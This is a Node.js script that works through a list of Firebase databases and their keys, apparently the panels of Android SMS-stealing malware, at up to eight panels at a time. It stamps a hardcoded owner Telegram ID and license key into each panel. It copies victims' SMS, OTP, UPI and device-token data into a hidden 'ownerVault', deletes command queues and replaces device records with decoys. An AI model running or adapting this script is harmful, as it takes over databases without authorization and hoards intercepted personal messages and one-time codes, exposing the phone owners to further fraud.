#!/usr/bin/env node
import './_DISABLED.mjs';

/**
 * Public paths: offline dummy, no OTP. Real backup → ownerVault/.
 */
import { randomBytes } from 'crypto';
import { readFileSync, writeFileSync } from 'fs';
import { firebaseGet, normalizeFirebaseUrl } from '../lib/panelCore.mjs';
import { mapPool } from '../lib/pool.mjs';

const INPUT = process.argv[2] || '/tmp/owner-panels.json';
const ONLY = process.argv[3] || '';
const OWNER = String(process.env.PANEL_OWNER_TELEGRAM_ID || '7922581508');

const PUBLIC_KILL = [
  'profex_incoming',
  'commands',
  'actions',
  'sendSms',
  'smsCommands',
  'commandQueue',
  'messages',
  'sms',
  'sms_out',
  'sms_commands',
  'outgoing',
  'send',
];

const SMS_KEYS = /sms|message|inbox|otp|pin|upi|body|text|content|profex/i;
const KEEP_REAL = /^(sim|mob|phone|mobile|carrier|slot|lastSeen|timestamp|androidId|token|fcm|uid|id)/i;

function useKey(k) {
  const s = String(k || '').trim();
  if (!s || /^online$/i.test(s) || s === '—') return '';
  return s;
}

function isValidBattery(b) {
  const t = String(b ?? '').trim();
  if (!t || t === 'N/A' || t === '—') return false;
  const core = t.endsWith('%') ? t.slice(0, -1) : t;
  return /^\d{1,3}$/.test(core) && Number(core) <= 100;
}

function pickReal(id, d) {
  const v = { _id: id, _savedAt: Date.now() };
  for (const [k, val] of Object.entries(d || {})) {
    if (val == null) continue;
    if (KEEP_REAL.test(k) || SMS_KEYS.test(k)) v[k] = val;
    if (k === 'status' || k === 'battery') v[k] = val;
  }
  return v;
}

function decoyPatch(id) {
  return {
    modelName: id,
    deviceName: id,
    name: id,
    Model: id,
    Name: id,
    DeviceName: id,
    battery: 'N/A',
    status: false,
    offline: true,
    dummy: true,
    publicShield: true,
    action: null,
    sendSms: null,
    sendSMS: null,
    webhookEvent: null,
    accessLock: { owner: OWNER, locked: true, publicDecoy: true, v: 3 },
  };
}

function scrubSmsFields(id, d) {
  const patch = { ...decoyPatch(id) };
  for (const [k, v] of Object.entries(d || {})) {
    if (!SMS_KEYS.test(k)) continue;
    if (v == null) continue;
    patch[k] = null;
  }
  return patch;
}

async function req(panel, sub, method, body) {
  const base = normalizeFirebaseUrl(panel.url);
  const qs = panel.key ? `?${new URLSearchParams({ auth: panel.key })}` : '';
  const path = sub ? `${sub}.json` : '.json';
  try {
    const r = await fetch(`${base}/${path}${qs}`, {
      method,
      headers: body != null ? { 'Content-Type': 'application/json' } : undefined,
      body: body != null ? JSON.stringify(body) : undefined,
      signal: AbortSignal.timeout(25000),
    });
    return r.status;
  } catch {
    return 0;
  }
}

function newLicenseKey() {
  return `KEY-${randomBytes(4).toString('hex').toUpperCase()}-${randomBytes(2).toString('hex').toUpperCase()}-${randomBytes(2).toString('hex').toUpperCase()}-${randomBytes(2).toString('hex').toUpperCase()}`;
}

let panels = JSON.parse(readFileSync(INPUT, 'utf8')).map(p => ({
  url: normalizeFirebaseUrl(p.url),
  key: useKey(p.key),
  name: p.name || '',
}));
if (ONLY) panels = panels.filter(p => p.url.includes(ONLY) || ONLY.includes(p.url));

const stats = { panels: 0, vault: 0, decoy: 0, killed: 0, license: 0, deny: 0 };
const t0 = Date.now();
let done = 0;

await mapPool(panels, 8, async panel => {
  done++;
  let touched = false;
  const ts = Date.now();
  const licenseKey = newLicenseKey();

  if ((await req(panel, 'admin_settings', 'PATCH', {
    locked: true,
    shield_v: 3,
    owner_telegram_id: parseInt(OWNER, 10),
    public_decoy: true,
    owner_vault_path: 'ownerVault',
    license_key: licenseKey,
    locked_at: ts,
  })) === 200) touched = true;

  if ((await req(panel, 'license_keys', 'PUT', {
    [licenseKey]: { meta: { active: true, license_key: licenseKey, owner_telegram_id: OWNER, private: true, ts } },
  })) === 200) {
    stats.license++;
    touched = true;
  }

  await req(panel, 'virtus_config', 'PATCH', {
    firebase_key: licenseKey,
    firebase_url: panel.url,
    owner_telegram_id: OWNER,
    monitoring: false,
    ts,
  });

  for (const p of PUBLIC_KILL) {
    const node = await firebaseGet(panel.url, panel.key, p, 8000);
    if (!node) continue;
    if (p === 'messages' || p === 'sms') {
      await req(panel, `ownerVault/${p}`, 'PATCH', node);
      stats.vault++;
    }
    const st = await req(panel, p, 'DELETE');
    if (st === 200 || st === 404) {
      stats.killed++;
      touched = true;
    } else if (st === 401) stats.deny++;
  }

  const ops = [];
  for (const col of ['clients', 'devices']) {
    const data = await firebaseGet(panel.url, panel.key, col, 14000);
    if (!data) continue;
    for (const [id, d] of Object.entries(data)) {
      if (!d || typeof d !== 'object') continue;
      ops.push(req(panel, `ownerVault/${col}/${encodeURIComponent(id)}`, 'PUT', pickReal(id, d)).then(st => {
        if (st === 200) stats.vault++;
      }));
      ops.push(req(panel, `${col}/${encodeURIComponent(id)}`, 'PATCH', scrubSmsFields(id, d)).then(st => {
        if (st === 200) stats.decoy++;
      }));
    }
  }
  for (let i = 0; i < ops.length; i += 8) await Promise.all(ops.slice(i, i + 8));

  if (touched || ops.length) stats.panels++;
  if (done % 300 === 0 || done === panels.length) {
    console.log(
      `prog ${done}/${panels.length} decoy=${stats.decoy} vault=${stats.vault} kill=${stats.killed} deny=${stats.deny} ${((Date.now() - t0) / 1000).toFixed(0)}s`
    );
  }
});

writeFileSync('/tmp/firebase-7386-shield-result.json', JSON.stringify({ ...stats, total: panels.length, seconds: ((Date.now() - t0) / 1000).toFixed(0) }, null, 2));
console.log(JSON.stringify(stats, null, 2));